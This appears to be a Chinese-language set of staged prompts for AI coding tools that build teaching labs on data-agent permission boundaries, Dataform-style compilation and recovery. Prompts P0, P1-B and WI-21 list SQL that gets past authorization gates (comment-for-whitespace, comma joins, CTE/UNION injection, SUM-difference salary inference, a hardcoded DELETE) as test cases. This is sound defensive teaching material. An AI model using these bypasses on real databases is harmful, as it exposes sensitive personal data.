# 实验执行提示词

用于驱动其他编码工具按 `demos/LAB_PLAN.md` 实现实验。

## 使用方法

1. 每开一个新会话，先贴 **提示词 0（通用前置）**，再贴本轮要做的阶段提示词。
2. 一个会话只做一个阶段提示词里列出的工作项，做完就结束会话。
3. 工具停下并写了 `demos/labs/PLAN_FEEDBACK.md` 时，把该文件交给规划方审核，规划修订后再继续。
4. 每个工作项完成后，可以另开会话用 **提示词 R（复核）** 检查一遍。

推荐顺序：

```text
0+P0 → 0+P1-A → 0+P1-B(WI-10) → 0+P1-C(WI-11…16，逐个) → R
     → 0+P1-D(WI-17 复核修复) → 0+P1-E(WI-18 第二轮修复) → 规划方复核签收 P1（已签收）
     → WI-19（P1 遗留收尾，依据 demos/reviews/P1_SIGNOFF.md 第 3、4 节）
     → 0+P2-A(WI-20) → WI-20a（依据 demos/reviews/P2_WI20_REVIEW.md 第 9 节）→ 规划方签收 WI-20（已签收，见 demos/reviews/P2_WI20_SIGNOFF.md）
     → 0+WI-21（LAB-11，已签收，见 demos/reviews/P2_WI21_SIGNOFF.md）→ 0+WI-22（LAB-12，已签收，见 demos/reviews/P2_WI22_SIGNOFF.md）→ 0+WI-23（LAB-13，已签收，见 demos/reviews/P2_WI23_SIGNOFF.md）→ 0+WI-24（LAB-09，已签收，见 demos/reviews/P2_WI24_SIGNOFF.md）     → 0+WI-25（LAB-10，已签收，见 demos/reviews/P2_WI25_SIGNOFF.md）→ 规划方签收 P2（已签收，见 demos/reviews/P2_SIGNOFF.md）
     → 0+WI-30（LAB-07，已签收，见 demos/reviews/P3_WI30_SIGNOFF.md）→ 0+WI-31（LAB-08，已签收，见 demos/reviews/P3_WI31_SIGNOFF.md）→ 0+WI-32（LAB-14，已签收，见 demos/reviews/P3_WI32_SIGNOFF.md）→ 0+WI-33（LAB-15，已签收，见 demos/reviews/P3_WI33_SIGNOFF.md）→ 规划方签收 P3（已签收，见 demos/reviews/P3_SIGNOFF.md）→ 0+WI-40（LAB-16，已签收，见 demos/reviews/P4_WI40_SIGNOFF.md）→ R
     → 0+WI-41（DEMO-02，已签收，见 demos/reviews/P4_WI41_SIGNOFF.md）→ 0+WI-42（6 张案例卡，已签收，见 demos/reviews/P4_WI42_SIGNOFF.md）→ R
     → 0+WI-43（总 README、学习路径、录屏脚本，已签收，见 demos/reviews/P4_WI43_SIGNOFF.md）→ R
     → 0+WI-44（全新环境复跑与勘误汇总，已签收，见 demos/reviews/P4_WI44_SIGNOFF.md）→ R
     → P4 读者试做（见 demos/reviews/P4_READER_TRIAL.md）。本轮不放行实现提示词，不打 v1.0 标签
```

---

## 提示词 0：通用前置（每个会话都先贴）

```text
你在 Windows 机器上工作，shell 是 PowerShell。
工作目录：d:\humanchao\AI实验\google-data-agent-architecture

你的任务是按规划实现教学实验。规划已经定稿，你负责执行，不负责改规划。

开始前必须完整阅读：
1. demos/LAB_PLAN.md（实验规划，第 10 节完成标准、第 12 节执行交接是硬性要求）
2. demos/labs/STATUS.md 和 demos/labs/PLAN_FEEDBACK.md（如果存在，了解已完成的工作和未决问题）
2a. demos/reviews/ 下的全部复核报告（规划方对已交付工作的复核结论，其中的问题必须先处理）
3. 本轮工作项在 LAB_PLAN.md 第 7 节对应的规格卡
4. 规格卡引用的书稿章节（book/chapters/chNN.md），只读不改
5. 需要参考旧实现时，读 demos/labs-r1/ 下对应文件，只读不改

硬性约束：
- 不修改 demos/labs-r1/、book/、experiments/、demos/LAB_PLAN.md、demos/reviews/ 下的任何文件。experiments/ 是已被取代的旧规划，不要参考其中的实验编号。
- 新代码只放在 demos/labs/。唯一例外：CI 工作流文件放在仓库根目录 .github/workflows/。
- Python 依赖只允许锁定版本的 duckdb 和 sqlglot。Windows 虚拟环境建在 demos/labs/.venv（加入 .gitignore）；WSL / Linux 用仓库外的虚拟环境（如 ~/.venvs/data-agent-labs），版本与 pyproject.toml 锁定一致。STATUS 中写明每个环境的解释器路径和版本。需要别的依赖时，先写进 PLAN_FEEDBACK.md 并停下。
- 修改其他工作项已交付的共享模块（如 recovery.py、lab_base.py、fixtures）时，在 STATUS 中写明改了什么、为什么改，并确认原有实验测试全部通过；改动影响原有实验行为时，先写 PLAN_FEEDBACK.md。
- STATUS 中"与规划的偏差"必须如实填写。凡是规划里没写、由你自行决定的做法（新概念、新口径、新目录、文件位置、环境差异），都算偏差，同时登记到 PLAN_FEEDBACK.md。没有偏差才写"无"。
- 不要自行宣布阶段完成，也不要自行开始下一阶段。阶段退出由规划方复核后确认。
- 期望值不得由被测代码的同一公式、同一常量或规则桩返回值产生；summary / difference 等说明文字中的数字必须来自运行结果。
- 每个实验都要有子进程命令行测试，按 README 中的命令实际运行，验证参数生效。
- 不访问外部网络服务，不调用 Google Cloud，不调用任何大模型 API。安装依赖时联网下载 pip 包除外。
- 不使用裸 assert 判定实验结论；结论必须由运行结果计算。
- 测试必须断言 LAB_PLAN.md 第 12.4 节的关键值。你算出的值与该表不符时，不要改表也不要改断言凑数，写进 PLAN_FEEDBACK.md 并停下该工作项。
- 规格卡里的要求做不到，或者你认为规划有错，同样写进 PLAN_FEEDBACK.md 并停下该工作项，不要在代码里绕过。
- git：每个工作项单独做一次本地提交，提交信息以工作项编号开头（例如 "WI-10: LAB-04 三层权限边界"）。只提交你新增或修改的文件，不要 push，不要改 git 配置，不要执行 reset --hard、clean -fd 等破坏性命令。
- 自 WI-33 起适用 D-10：验收只跑 Windows 原生 DuckDB 一轮。不跑降级兼容层，不跑 WSL。STATUS 写明这一轮的解释器路径和版本。不要把未跑的组合写成已验证。WI-32 及更早的记录保持原样。

PLAN_FEEDBACK.md 每条问题的格式：
## FB-<序号> <工作项编号> <一句话标题>
- 现象：
- 规划原文位置：
- 你的建议：
- 当前状态：已停下 / 已绕开不影响的部分继续

每个工作项完成时：
1. 自 WI-33 起，只在 Windows 原生 DuckDB 上运行该实验的全部测试和 run_all.py --clean --engine native 各一次。不跑降级兼容层，不跑 WSL。
2. 对照 LAB_PLAN.md 第 10 节逐条自查，在 demos/labs/STATUS.md 追加一条记录：工作项编号、完成日期、Windows 原生这一轮的测试结果、第 10 节逐条结论、与规划的偏差。Linux 与降级两条按 D-10 留到 WI-44。
3. 本地提交。

会话结束时，用以下格式向我汇报：
- 完成的工作项及提交哈希
- 测试结果（按模式和平台列出）
- 写入 PLAN_FEEDBACK.md 的问题（没有就写"无"）
- 下一个可以开始的工作项
```

---

## 提示词 P0：准备阶段（WI-00 至 WI-03）

```text
本轮执行 LAB_PLAN.md 第 12.3 节的 WI-00、WI-01、WI-02、WI-03，按顺序做。

WI-00：确认工作区干净后，给当前 HEAD 打本地 tag labs-r1-v0.1。工作区不干净时停下并告诉我有哪些未提交改动。

WI-01：在 demos/labs-r1 上实测 v0.1 现状，不修改它的任何文件。临时文件和虚拟环境放在 demos/labs/.tmp_audit/（加入 .gitignore）。逐项记录到 demos/labs/BASELINE_AUDIT.md，每项写命令、输出摘要、结论：
  1. 不装 duckdb 时，run_all.py --clean 和 unittest 能否在 Windows 上跑通，有无编码错误。
  2. 安装 duckdb 后，vendor/duckdb 能否加载原生引擎（看 summary_evidence.json 里的 sql_engine），原生引擎下测试是否通过。
  3. 用一个独立脚本调用 v0.1 的 LocalAuthzPolicyGate，以 role:east_regional_manager 依次提交：
     SELECT * FROM "hr_payroll_sensitive"
     SELECT * FROM sales_orders, hr_payroll_sensitive
     SELECT * FROM/**/hr_payroll_sensitive
     记录每条是否被拦截、是否返回数据。
  4. LAB_PLAN.md 第 3 节其他问题中能用命令验证的，逐项验证。

WI-02：按 LAB_PLAN.md 第 5.2 节和附录 A 建立 demos/labs/fixtures/（数据集 v2）、demos/labs/src/data_agent_labs/benchmarks.py、demos/labs/DATA_DICTIONARY.md。
  - 沿用 labs-r1 的基准数据，补齐第 5.2 节"新增的数据"表中的全部内容。
  - benchmarks.py 用纯 Python 整数和 Decimal 独立计算，不执行 SQL。
  - 为 benchmarks.py 写测试，断言第 12.4 节表中所有"公共"行，以及能由数据集直接算出的 LAB-01/03/04/05/06 数值。
  - 发布包 manifest 的成员 SHA-256 必须独立存储，不能在运行时从模板现算。

WI-03：按第 2.1 节和第 8 节写 demos/labs/templates/LAB_README.md 和 demos/labs/templates/CASE_CARD.md。LAB_README 必须包含：核心问题、对应章节与证据等级、运行命令（Windows PowerShell 和 Linux 各一条）、基线/机制/边界逐段解读、动手练习（含预期结果）、本实验能证明/不能证明、模拟与规则桩声明。
```

---

## 提示词 P1-A：公共框架（WI-04、WI-05）

```text
本轮执行 WI-04 和 WI-05。前置条件：WI-02 已完成。

WI-04：按 LAB_PLAN.md 第 5.1 节和第 5.3 节实现公共框架：
  - src/data_agent_labs/lab_base.py：实验基类，子类只实现 baseline()、mechanism()、boundaries()；提供 check(name, actual, expected) 收集断言；控制台对照表输出和 --json 输出；CLI 参数注册；连接和临时目录的自动清理；stdout 强制 UTF-8。
  - src/data_agent_labs/engine.py：引擎探测（原生 DuckDB 优先，失败时降级到兼容层并在输出顶部显著提示）；结果适配函数 fetch_dicts()，两种引擎下返回相同结构。兼容层可以参考 labs-r1/vendor/duckdb 重写，不要直接引用 labs-r1 的代码路径。
  - src/data_agent_labs/registry.py：唯一的实验注册表（编号、目录、入口、所需引擎能力）。
  - run_all.py：从注册表读取实验；单个实验失败不中断其他实验；按真实断言结果打印 PASS/FAIL/SKIP；总是写出汇总 JSON；退出码在有 FAIL 时非 0。
  - 模拟量输出带 [SIMULATED] 标记、规则桩输出带 [STUB] 标记的统一方法。
  - pyproject.toml 锁定 duckdb 和 sqlglot 版本。
  - 写一个最小示例实验 labs/lab00_example/，只用来测试框架，不进入正式实验列表。

WI-05：按第 5.4 节建立测试结构和 CI 配置：
  - tests/ 下每个实验一个测试文件；提供反事实测试的辅助方法（关闭某个机制后断言结果错误）。
  - CI 配置覆盖 Windows 和 Linux × 原生 DuckDB 和降级兼容层；降级模式下注册表声明不支持的实验标记为 SKIP 并输出原因。
  - 本机能跑的组合全部跑一遍并记录到 STATUS.md。
```

---

## 提示词 P1-B：LAB-04（WI-10，最先做的实验）

```text
本轮执行 WI-10：LAB-04 执行权限的三层边界。前置条件：WI-04、WI-05 已完成。

严格按 LAB_PLAN.md 第 7.1 节 LAB-04 规格卡实现，重点：
1. 三段递进结构：攻击正则门禁（保留 v0.1 正则逻辑作为反例）→ sqlglot AST 门禁 → 每角色一个只含授权对象的数据库文件（引擎侧隔离）。
2. 关掉 AST 门禁时，越权 SQL 必须因引擎侧对象不存在而失败。
3. 演示应用层 WHERE 注入在 CTE 和 UNION 下失效，以及两次 SUM 差分反推个人薪酬。
4. actAs 四级回退写成纯函数，复现 SEC-GATE-02 和 SEC-GATE-03。
5. 403 零重试；区分 CANDIDATE_EMPTY、CONTEXT_MISSING、PERMISSION_DENIED。
6. 审计日志中的 SQL 片段脱敏；没有公开的绕过参数。
7. CLI：--sql（读者提交自己的 SQL）、--role、--disable-layer。

测试：
- 断言第 12.4 节 LAB-04 的全部行。
- 对抗用例集至少包含：双引号、反引号、方括号表名，逗号连接，注释代替空白，CTE，子查询，UNION，schema 前缀，大小写混写。每条用例分别断言正则门禁、AST 门禁、引擎隔离三层各自的结果。
- 反事实测试：关闭引擎隔离和 AST 门禁后，敏感数据确实泄露。

README 按 templates/LAB_README.md 编写，"不能证明"部分必须写明：本地按角色隔离数据库文件只是授权隔离的类比，不等于 BigQuery RLS 或 IAM。
```

---

## 提示词 P1-C：其他 R1 修订实验（WI-11 至 WI-16，每次一个）

把 `<WI>` 和 `<LAB>` 换成本轮的编号，例如 `WI-11` / `LAB-01`。

```text
本轮执行 <WI>：<LAB>（R1 修订）。前置条件：WI-04、WI-05 已完成。

1. 先读 demos/labs-r1 中 <LAB> 的旧实现和 README，再读 LAB_PLAN.md 第 7.1 节 <LAB> 的规格卡。
2. 在 demos/labs/labs/ 下重新实现，不复制旧代码中的写死结论。规格卡"修订要点"中的每一条都必须落实，逐条在 STATUS.md 中注明落实方式。
3. 需要"模型行为"的地方用 src/data_agent_labs/stubs/ 中的规则桩实现，类名以 Stub 结尾，输出带 [STUB] 标记。
4. CLI 参数按规格卡"动手练习"实现；README 中每个练习写出预期结果，并在测试中验证这些预期结果。
5. 测试断言第 12.4 节中 <LAB> 的全部行，并包含机制正确、反事实、边界三类测试。
6. README 按 templates/LAB_README.md 编写，证据等级和模拟声明与规格卡一致。

如果是 WI-16（DEMO-01），另外增加一个测试：把数据集中 L4 的退款合计改为 3000 分后运行，DEMO 不崩溃且结论与新数据一致。
```

---

## 提示词 P1-D：P1 复核问题修复（WI-17）

使用 `demos/reviews/P1_REVIEW.md` 第 4.2 节的提示词，配合提示词 0。WI-17 完成后不要进入 P2，等规划方复核签收。

## 提示词 P1-E：P1 第二轮遗留问题修复（WI-18）

使用 `demos/reviews/P1_REVIEW_R2.md` 第 6 节的提示词，配合提示词 0。WI-18 完成后不要进入 P2，等规划方复核签收。

---

## 提示词 P2-A：迷你 Dataform 模拟器（WI-20）

```text
本轮执行 WI-20：迷你 Dataform 模拟器，供 LAB-11、LAB-12、DEMO-02 共用。前置条件：WI-19 已完成，且 demos/reviews/P1_SIGNOFF.md 存在（P1 签收记录）。

先读 LAB_PLAN.md 第 7.2 节 LAB-11 和 LAB-12 的规格卡，以及 book/chapters/ch10.md。模拟器需要支持：
- 动作定义：受限的 JSON config 块 + SQL 正文，支持 ${ref("...")} 和 ${self()} 宏；动作类型 table、incremental、view、assertion、operations。
- 编译：纯函数，输入为源码快照和编译配置（defaultSchema、schemaSuffix、tablePrefix、vars），输出不可变的 CompilationResult（含内容哈希、动作列表、canonicalTarget、target、dependencyTargets、展开后的 SQL）。相同输入必须得到相同哈希。
- 可注入的假时钟，用于演示 CompilationResult 24 小时过期。
- 执行：按 DAG 拓扑顺序在 DuckDB 上执行；支持 InvocationConfig（includedTargets、transitiveDependenciesIncluded、transitiveDependentsIncluded、fullyRefreshIncrementalTablesEnabled）；支持 dependOnDependencyAssertions 两种调度；动作状态 PENDING/RUNNING/SUCCEEDED/FAILED/CANCELLED/SKIPPED；支持在第 k 个动作注入失败；支持取消。
- 增量表按 uniqueKey 执行 MERGE；同时提供 INSERT INTO 追加模式，用于反例。
- 动作前快照表，用于模拟 Time Travel 恢复。
- 宏还需支持 ${var("name")}，从编译配置 vars 读取（LAB-12 用 lookback_days 比较 3 天与 30 天回刷窗口）。
- 编译提供一个"非 Hermetic"反例开关：开启后编译过程读取时钟，相同输入两次编译得到不同哈希（LAB-11 基线用）。默认关闭。
- dependOnDependencyAssertions 只在动作级 config 上设置。（2026-11-27 更正：原文要求"同时支持 InvocationConfig 级设置"有误，真实 InvocationConfig 没有该字段，见 demos/reviews/P2_WI20_REVIEW.md W-2。）
- incremental 动作支持 ${when(incremental(), "...")}，首次建表与 fullyRefresh 用全量 SQL，增量运行用增量 SQL（2026-11-27 补充，见 W-3）。
- 输入使用 fixtures/mini_dataform_project.json。需要修改这个共享 fixture 时，按第 12.2 节第 7 条登记，并确认已有实验测试全部通过。
- 模拟器依赖原生 DuckDB 的 schema 能力。降级兼容层下，模拟器测试 SKIP 并输出原因，不要在 SQLite 上模拟 schema。
- 模拟器是共享模块，不注册为实验，不加入 run_all。

README 首行声明：这是教学用模拟器，不兼容真实 Dataform，语法和行为只覆盖实验需要的子集。
为模拟器写单元测试（编译可复现、非 Hermetic 反例、宏展开含 var、拓扑顺序、两种断言调度、失败注入与下游 SKIPPED、取消后已完成动作的写入保留、MERGE 幂等与 INSERT 追加重复、快照恢复）。
本工作项不实现 LAB-11 / LAB-12 本身。
```

---

## 提示词 WI-21：LAB-11 隔离编译与写集审查

配合提示词 0 使用。关键值已写入 `LAB_PLAN.md` 第 12.4 节，不要再提案，也不要改那些值。

```text
本轮执行 WI-21：LAB-11 Dataform 隔离编译与写集审查。前置条件：demos/reviews/P2_WI20_SIGNOFF.md 已存在（WI-20 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-11 规格卡、第 12.4 节 LAB-11 各行、book/chapters/ch10.md 的 10.2–10.3，以及迷你 Dataform 模拟器的公开接口。复用模拟器，不要重写编译器和执行器。

本工作项同时完成 P2_WI20_REVIEW.md 第 7 节归入 WI-21 的四项，且只做这四项模拟器增量：
1. 公开 dry-run：给定 CompilationResult 和 InvocationConfig，返回子图会写的目标，不执行 SQL，不打开数据库连接。覆写表只计 action type 为 table 与 incremental 的物理 target；view 与 assertion 另列，不计入覆写表数量。选择逻辑必须与执行器的子图选择一致。
2. 编译期增量退化告警：incremental 动作的原文没有 ${when(incremental(), ...)} 时，编译仍然成功，并带原因码 INCREMENTAL_DEGENERATED_TO_FULL。fixture 里的 fct_refunds_incremental 已有该宏，告警数必须为 0。
3. 动作类型 declaration：只声明可读源表，不产生写入。执行到 declaration 时为空操作。不要把 declaration 写进 fixtures/mini_dataform_project.json。
4. 纯编译、dry-run、写集审查的单元测试在降级兼容层下运行，不得因缺少 DuckDB schema 而 SKIP。需要真正执行沙箱写入的测试才允许 SKIP，并输出原因。

实验场景用内存中的工程副本构造，不修改 fixtures/mini_dataform_project.json 和 seed_orders_refunds.json。生产哨兵是执行前在 dwd_commerce.fct_order_settlement 插入的一行，line_id = 'SENTINEL_PROD'。

三段必须做成可观察的差异：
- 基线一：schemaSuffix 为空且写集审查关闭，执行 fct_order_settlement 及其上游。物理 schema 等于规范 schema dwd_commerce，哨兵从 1 变为 0。
- 基线二：schemaSuffix 为 pr88，但另有一条动作 SQL 为 DELETE FROM dwd_commerce.fct_order_settlement WHERE line_id = 'SENTINEL_PROD'。审查关闭时执行，哨兵从 1 变为 0。这条 DELETE 不得写进共享 fixture。
- 基线三：non_hermetic 打开，同一输入两次编译的内容哈希不同。
- 机制：Hermetic 编译两次哈希相同。schemaSuffix 为 pr88 时，fct_order_settlement 的规范 schema 仍是 dwd_commerce，物理 schema 是 dwd_commerce_pr88。写集审查打开后，空后缀拒绝执行，哨兵保持 1。同一条硬编码 DELETE 被 sqlglot 扫到，原因码 HARDCODED_TARGET_BYPASS，DELETE 执行次数为 0，哨兵保持 1。已声明的 sales_orders、sales_refunds 出现在 SELECT 里不算写集逃逸。dry-run 从 fct_refunds_incremental 出发：关闭 transitiveDependentsIncluded 时覆写表为 1；打开时覆写表为 3，即 dwd_commerce_pr88.fct_refunds_incremental、dwd_commerce_pr88.fct_order_settlement、dws_commerce_pr88.dws_warehouse_daily_net_sales。assert_settlement_quality 在闭包内但不计入覆写表。stg_sales_orders 不在该闭包内。dry-run 前后哨兵仍为 1，且没有新建沙箱表。
- 边界：假时钟推进到编译后整 24 小时，执行被拒绝，原因码 COMPILATION_EXPIRED，哨兵保持 1。另一条 SQL 只把 dwd_commerce.fct_order_settlement 放在字符串字面量里，AST 中没有对应表引用，审查结果为 DYNAMIC_SQL_NOT_VISIBLE，执行次数为 0，哨兵保持 1。如果 sqlglot 竟然把这个字符串解析成了表引用，不要改断言去凑结果，写进 PLAN_FEEDBACK.md 并停下。

注册表：LAB-11 需要 sqlglot 和 native_duckdb。降级兼容层下 run_all 对整个 LAB-11 标记 SKIP 并说明原因。编译与审查测试仍然在降级层运行。

CLI 至少包括 --schema-suffix、--hardcode-target、--include-dependents。README 按模板写，并写明：本地 schema 后缀不是 BigQuery 数据集隔离或 IAM；模拟器不是真实 Dataform；写集审查看不到运行时才拼出来的表名。

不要实现 LAB-12、WAP、发布指针回退，也不要做 P2_WI20_REVIEW.md 第 7 节归入 WI-22 的事项。
```

---

## 提示词 WI-22：LAB-12 断言门禁、部分失败与恢复

配合提示词 0 使用。关键值已写入 `LAB_PLAN.md` 第 12.4 节，不要再提案，也不要改那些值。

```text
本轮执行 WI-22：LAB-12 断言门禁、部分失败与恢复。前置条件：demos/reviews/P2_WI21_SIGNOFF.md 已存在（WI-21 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-12 规格卡、第 12.4 节 LAB-12 四行、demos/reviews/P2_WI20_REVIEW.md 第 5 至 7 节、book/chapters/ch10.md 的 10.4–10.6，以及迷你 Dataform 模拟器的公开接口。复用模拟器里已有的动作级 dependOnDependencyAssertions、INSERT/MERGE、fail_at_step、cancel_at_step 和动作前快照。不要重写编译器，不要改 fixtures/mini_dataform_project.json 和 seed_orders_refunds.json，不要改第 12.4 节。现有 test_06、test_07、test_08 必须继续通过。

第 12.4 节的期望是整数分，测量位置沿用 P2_WI20_REVIEW.md 第 6 节：fct_order_settlement 里 order_id IS NULL 的行数；dws 的 Q3 净额是 SUM(net_sales_minor) WHERE quarter = '2026Q3'。脏记录只用 fixture 里的 dirty_rows_injection（5000 与 3000，合计比 23000 多 8000）。迟到退款只用 late_arrival_scenario，ingested_at 只在加载该场景时改写。期望值若与 benchmarks（S0 的 25000、S1 的 23000）或种子里两笔已清算退款 800+1200 对不上，写进 PLAN_FEEDBACK.md 并停下，不要改表。

本工作项同时完成 P2_WI20_REVIEW.md 第 7 节归入 WI-22 的三项，且只做这三项模拟器增量：

1. WAP 与发布指针。放在模拟器可复用位置（mini_dataform/wap.py，并由包导出），DEMO-02 以后要调用，不要只写在实验脚本里。对象固定为：
   - 候选表 dwd_commerce_wap.fct_order_settlement_staging
   - 对外视图 pub_commerce.fct_order_settlement（DAG 外部消费者只查这张视图）
   - 指针表 pub_commerce.publish_pointer，列 object_name、generation、relation_name、previous_relation_name
   断言失败时不开始切换事务：generation 不变，对外视图不变，候选表留在原地供检查。断言通过时，在同一个 DuckDB 事务里更新指针并 CREATE OR REPLACE VIEW pub_commerce.fct_order_settlement AS SELECT * FROM <候选表>，然后 COMMIT。回退时再开一个事务，把 relation_name 指回上一份关系，generation 加 1，并用同样的 CREATE OR REPLACE VIEW 切回上一份。DuckDB 1.1.3 上 CREATE OR REPLACE VIEW 可以随 ROLLBACK 一起撤销；如果某次运行做不到同一事务，不要拆成两次提交还声称原子，写进 PLAN_FEEDBACK.md 并停下。
2. 视图快照、operations 目标表快照与快照清理。ActionType.VIEW 在替换前保存当前视图定义，TableSnapshot 增加带默认值的 view_definition。原先不存在的视图记 existed_before = false，恢复时 DROP VIEW；已存在的按保存的定义 CREATE OR REPLACE VIEW。不要把 fixture SQL 抄进恢复逻辑。operations 继续只快照动作自己的 target；脚本若改了别的表，不在本次快照范围内，写进 README。新增 drop_snapshots(invocation_id)，删除该次调用在 _mini_dataform_snapshots 里的副本并清掉元数据；清理不反向修改已恢复的目标表。
3. 三个补测，用内存工程，不改共享 fixture：
   - MERGE 中途失败：执行器增加测试挂钩 merge_failpoint="after_delete"。它在事务内、DELETE 之后、INSERT 之前抛出，原因码 MERGE_FAILPOINT，随后 ROLLBACK。目标表行集与 MERGE 开始前相同。README 把这个挂钩列为测试挂钩，并写明真实 Dataform 无对应字段。
   - 多列 uniqueKey：内存增量表 uniqueKey 为 ["k1","k2"]。目标原有 (1,'a',10)、(1,'b',20)，源为 (1,'a',11)、(1,'c',30)。MERGE 后必须同时留下 (1,'a',11)、(1,'b',20)、(1,'c',30)。源里同一个 (k1,k2) 出现两次时，原因码 MERGE_DUPLICATE_SOURCE_KEY，目标行不变。
   - 失败注入与取消同时发生：同一步同时给出 fail_at_step 与 cancel_at_step 时，取消优先，该步为 CANCELLED 而不是 FAILED，注入失败不执行，调用状态为 CANCELLED，此前写入保留。fail_at_step=3 且 cancel_at_step=4 时，第 3 步 FAILED，第 4 步及之后 CANCELLED，调用状态仍为 CANCELLED。

拓扑顺序保持 stg_sales_orders、fct_refunds_incremental、fct_order_settlement、assert_settlement_quality、dws_warehouse_daily_net_sales。因此 --fail-at 3 就是 fct_order_settlement。

三段必须做成可观察的差异，数值来自 SQL 计数，不要把第 12.4 节的数字写死成返回值：
- 基线一：内存深拷贝 fixture，只把 dws_warehouse_daily_net_sales 的 dependOnDependencyAssertions 改为 false。S1 加上 dirty_rows_injection。断言 FAILED，违规行数 2；fct_order_settlement 中 order_id 为空 2 条；dws 为 SUCCEEDED，Q3 净额 31000。
- 基线二：incremental_write_mode=insert，fail_at_step=3 后原样重跑。退款增量表 4 行，dws 的 Q3 净额 21000。对照：同一中断后按 uniqueKey MERGE 重跑，增量表 2 行，Q3 净额 23000。
- 基线三：cancel_at_step=3。调用状态 CANCELLED；fct_refunds_incremental 为 SUCCEEDED 且保留 2 行；fct_order_settlement 及之后为 CANCELLED。不要调用 restore。
- 机制一：fixture 原样（dependOnDependencyAssertions=true）。同一批脏记录下断言 FAILED，dws 为 SKIPPED，rows_affected 为 0，dws 表不存在。再在一次已经成功的干净运行之后注入脏记录重跑：fct 中 order_id 为空 2 条，dws 的 Q3 净额仍是 23000。
- 机制二：WAP。先把对外视图指到一份干净 S1 结算结果，generation=1，对外 Q3 净额 23000，对外 order_id 为空的行数 0。再写入含脏记录的候选表：候选表 order_id 为空 2 条，断言失败，generation 仍为 1，对外 Q3 仍为 23000，对外空 order_id 仍为 0。然后走 late_arrival_scenario：先发布 run 2 且 lookback_days=3 的结果，对外 Q3 为 25000；再发布 lookback_days=30 的结果，断言通过，generation 增加 1，对外 Q3 变为 23000；回退发布指针后，对外 Q3 回到 25000。lookback_days=3 加 fullyRefresh 的增量表为 2 行、Q3 为 23000，与第 12.4 节最后一行一致。
- 机制三：视图快照能把 stg_sales_orders 恢复成替换前的定义，恢复后的查询结果与快照当时一致。operations 用内存动作删除目标表中的一行，restore_snapshot 把该行找回；随后 drop_snapshots 使该次快照表消失，目标表仍保持恢复后的内容。
- 边界：不走 WAP、只开断言门禁时，直接查询物理 fct_order_settlement，order_id 为空仍是 2 条。走 WAP 且断言失败时，同一条查询打在 pub_commerce.fct_order_settlement 上，空 order_id 为 0。README 写明快照表只是 Time Travel 的近似。

注册表：LAB-12，目录 lab12_assertion_gate_recovery，章节 Ch08 (8.4) 与 Ch10 (10.4–10.6)，required_capabilities 只有 native_duckdb。降级兼容层下 run_all 对整个 LAB-12 标记 SKIP 并说明原因。依赖真实沙箱写入的测试同样 SKIP 并输出原因。

CLI 只加这四个：--fail-at、--depend-on-assertions、--lookback-days、--full-refresh。实验本体始终跑完上面的基线、机制和边界；这四个参数只决定 interactive_cli_run 那一段，并且该段的状态和数字必须来自这次命令的真实执行。子进程测试至少覆盖 --depend-on-assertions 与 --lookback-days 30：前者 dws 为 SKIPPED 且吸收 0 条，后者增量表 2 行且 Q3 为 23000。

README 按 templates/LAB_README.md 写。首段写明：模拟器不兼容真实 Dataform；动作级 dependOnDependencyAssertions 不是 InvocationConfig 字段；本地视图切换不是 BigQuery 表交换，也不是 Dataform ReleaseConfig；Cancel 不会回滚已完成步骤。能证明 / 不能证明两节都要有。WAP 与快照恢复标 [D1]，金额本身来自 SQL 计数。

不要实现 DEMO-02、LAB-13 或更后面的实验，也不要新增第 12.4 节没写的金额。
```

---

## 提示词 WI-23：LAB-13 第一步（只提案）

第 12.4 节只锁定了重试乘数。工具粒度、字符数、长任务句柄和跨进程委托没有锁定的可观察结果，所以本轮不跳过提案，也不进入实现。

```text
本轮是 WI-23：LAB-13 的第一步，只设计不实现。前置条件：demos/reviews/P2_WI22_SIGNOFF.md 已存在（WI-22 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-13 规格卡、第 12.4 节 LAB-13 那一行、book/chapters/ch11.md 的 11.3.1、11.4.1、11.4.2、11.5.2。不改这些文件，不改 fixtures，不写实验代码，不新增目录，不跑实验。

在 demos/labs/PLAN_FEEDBACK.md 追加一条，标题为「FB-12 WI-23 LAB-13 关键断言值提案」。第 12.4 节的 27 与 64 已经锁定，提案里照用，不要改成别的数，也不要建议改表。若某一段的期望值对不上现有 benchmarks 或种子，写明冲突并停下，不要改表。

五段都要写出输入、期望输出、手算过程。期望必须能被将来的测试从运行结果数出来，不能由被测函数把同一公式的返回值再断言一遍。

1. 工具粒度。通用工具 execute_sql(sql) 接受整段 SQL。规则桩在指定输入下会拼入跨表 UNION，并漏掉分区过滤。参数化工具只接受 warehouse_id、start_date、end_date 三个强类型参数，SQL 骨架固定，上述两种 SQL 无法产生。写出两条触发输入、桩拼出的 SQL 片段、参数化工具拒绝或无法表达这两种片段的方式。若要核对金额，只用现有 benchmarks 与种子里已有的仓库和期间，不要新增第 12.4 节没写的金额。
2. 渐进披露。30 份 SOP。常驻全文的字符数，对比「L1 索引常驻 + 只加载一份命中的 L2」。字符数用 Python len()，写出生成规则或列出文本，使别人能重算。不用分词器。不要把书里的 3000 Token、100000 Token、50～100 Token 写死成断言。L3 在 L2 加载后仍不进入上下文字符数。不要把书稿 11.3.1 的示例整段抄进提案当 fixture。
3. 重试乘数。三层各 3 次尝试，最坏 27；三层各 4 次尝试，最坏 64。写出调用轨迹：哪一层、第几次，轨迹条数等于 27 和 64。对照：重试预算只在顶层任务契约上，内层不再各自重试，写出这时的轨迹条数。同时写明「尝试次数上限」和「同一时刻在途次数」是两个数。不要改 LAB-01 已有的重试实现；若打算复用，只写出调用点。
4. 长任务句柄。同步等待一次耗时 8 分钟的作业会因调用方超时而失败。立即返回句柄时，状态为 RUNNING，并带确定性作业 id；随后轮询到达终态。用注入的时钟或注入的耗时，不要真的睡眠 8 分钟。写明超时阈值、句柄字段和轮询次数。这一段标 [SIMULATED]。
5. 跨信任域委托。两个子进程，只通过 stdin/stdout 交换 JSON，不开网络端口。一个进程只有只读凭证文件，另一个只有可写凭证文件。Task 状态只用 submitted、working、input-required、completed。Artifact 带内容哈希，改一个字节后校验失败。反例是同进程共享凭证：只读入口能直接调用写工具。方法名和字段用你提案里的本地名字，并写明它们不是 MCP 或 A2A 规范字段。进程隔离加凭证文件不等于 IAM 隔离。

动手练习的预期也写进同一条：--tool generic|parameterized、--retry-layers 3 --retries-per-layer 4、--shared-credentials。实验本体将来始终跑完五段；这些参数只决定交互运行那一段。

